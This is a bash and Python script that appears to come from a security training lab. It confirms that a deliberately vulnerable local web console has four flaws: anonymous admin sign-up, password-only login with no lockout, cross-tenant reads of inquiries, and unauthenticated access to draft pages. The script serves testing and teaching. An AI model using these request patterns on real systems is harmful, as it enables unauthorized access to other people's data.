#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、4つの層の不備が再現できることを確かめる。
# 期待どおりに再現できなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21580}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready, up to 40s) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  # service だけを確かめる（solution に当てたときも、攻撃が防がれたかどうかを下の検査で判定するため）
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-site-console" and d.get("tenants")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-site-console did not become ready on ${BASE_URL}" >&2
  exit 1
fi

python3 - <<'PY'
import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ["BASE_URL"]
RUN = secrets.token_hex(6)  # 検査の目印は実行のたびに変える


def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)


def http(method, path, body=None, token=None):
    headers = {}
    data = None
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # 接続できない・タイムアウトは再現失敗として止める
        fail(f"{method} {path}: transport error {e!r}")


def jload(text, label):
    try:
        return json.loads(text)
    except Exception:
        fail(f"{label}: response is not JSON: {text[:200]!r}")


print("=== [1] Internal batch admin console: anonymous operator sign-up through the public gateway ===")
email = f"probe-{RUN}@example.invalid"
st, body = http("POST", "/internal/batch-admin/operators", {"email": email, "display_name": "probe"})
if st != 201:
    fail(f"expected 201 for anonymous operator sign-up via gateway, got {st} {body[:200]}")
op_token = jload(body, "sign-up").get("api_token")
if not isinstance(op_token, str) or not op_token:
    fail("sign-up response has no api_token")
st, body = http("GET", "/internal/batch-admin/accounts", token=op_token)
if st != 200:
    fail(f"expected 200 for account list with self-created operator token, got {st}")
emails = [x.get("login_email") for x in jload(body, "accounts").get("items", [])]
if "taro.yamada@example.invalid" not in emails or len(emails) != 4:
    fail(f"expected 4 customer login emails, got {emails}")
print(f"REPRODUCED [1]: operator {email} was created without authentication and listed {len(emails)} customer login emails.")

print("=== [4] Login defense: password alone yields a session, and failures are never limited ===")
st, body = http("POST", "/api/login", {"email": "taro.yamada@example.invalid", "password": "demo-pass-yamada"})
d = jload(body, "login")
if st != 200 or d.get("status") != "ok" or not d.get("session_token"):
    fail(f"expected password-only login to return a session, got {st} {body[:200]}")
yamada = d["session_token"]
st, body = http("GET", "/api/me", token=yamada)
if st != 200 or jload(body, "me").get("email") != "taro.yamada@example.invalid":
    fail(f"password-only session does not work on /api/me: {st}")
for i in range(10):
    st, body = http("POST", "/api/login", {"email": "kenta.watanabe@example.invalid", "password": f"wrong-{RUN}-{i}"})
    if st != 401:
        fail(f"wrong password attempt {i + 1} expected 401, got {st}")
st, body = http("POST", "/api/login", {"email": "kenta.watanabe@example.invalid", "password": "demo-pass-watanabe"})
d = jload(body, "login after failures")
if st != 200 or not d.get("session_token"):
    fail(f"expected correct password to still succeed after 10 failures, got {st} {body[:200]}")
print("REPRODUCED [4]: password-only login issued a session, and 10 wrong passwords did not lock the account.")

print("=== [2] Tenant boundary: logged-in user of site-a reads site-b inquiries ===")
st, body = http("GET", "/api/inquiries?tenant_id=2", token=yamada)
names = [x.get("contact_name") for x in jload(body, "inquiries").get("items", [])] if st == 200 else []
if st != 200 or "伊藤 美咲" not in names:
    fail(f"expected cross-tenant list (tenant_id=2) to return 伊藤 美咲, got {st} {names}")
st, body = http("GET", "/api/inquiries/301", token=yamada)
if st != 200 or "090-0000-0031" not in body:
    fail(f"expected cross-tenant detail 301 to be readable, got {st}")
print("REPRODUCED [2]: site-a user read site-b inquiries via tenant_id and site-c inquiry 301 by id.")

print("=== [3] Non-public pages without login ===")
st, body = http("GET", "/api/public/pages/1002")
if st != 200 or "DRAFT-A-CAMPAIGN" not in body:
    fail(f"expected anonymous draft page by id, got {st}")
st, body = http("GET", "/api/public/sites/site-b/pages")
if st != 200 or "PRIVATE-B-MEMBERS" not in body:
    fail(f"expected anonymous site page list to include private page, got {st}")
st, body = http("GET", "/s/site-c/price-plan?preview=1")
if st != 200 or "DRAFT-C-PRICE" not in body:
    fail(f"expected anonymous preview of draft page, got {st}")
print("REPRODUCED [3]: anonymous visitor read draft/private pages by id, by site list, and by ?preview=1.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
